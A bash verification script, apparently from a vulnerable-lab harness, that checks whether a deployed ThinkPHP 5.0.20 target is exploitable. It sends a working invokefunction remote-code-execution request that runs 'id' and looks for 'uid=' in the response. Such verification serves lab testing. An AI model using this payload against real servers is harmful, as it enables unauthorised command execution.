#!/usr/bin/env bash
#
# Ground-truth verification for the thinkphp_5_rce native vuln role.
#
# CONVENTION (every deploy_native role ships one of these):
#   Usage:  verify.sh <target_host> [port]
#   Runs the role's ground-truth exploit against a deployed target and greps the
#   response for the vuln's success signal.
#   Exit 0 = exploit reproduced (PASS)   ·   Exit 1 = signal not found (FAIL)
#   Prints one PASS/FAIL summary line (parseable) + evidence.
#
# This vuln: ThinkPHP 5.0.20 RCE via invokefunction. Signal: `uid=` (from `id`).
set -uo pipefail

ROLE="thinkphp_5_rce"
HOST="${1:?usage: verify.sh <target_host> [port]}"
PORT="${2:-8080}"
SIGNAL='uid='

# -g disables curl globbing so the [] in the query string are sent literally.
URL="http://${HOST}:${PORT}/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"
OUT="$(curl -sg --max-time 20 "$URL" 2>/dev/null)"

if grep -q "$SIGNAL" <<<"$OUT"; then
  echo "PASS  ${ROLE}  ${HOST}:${PORT}  (signal: ${SIGNAL})"
  grep -o 'uid=[^ <]*' <<<"$OUT" | head -1
  exit 0
else
  echo "FAIL  ${ROLE}  ${HOST}:${PORT}  (signal '${SIGNAL}' not found)"
  echo "---- response (first 300 chars) ----"
  printf '%s\n' "${OUT:0:300}"
  exit 1
fi
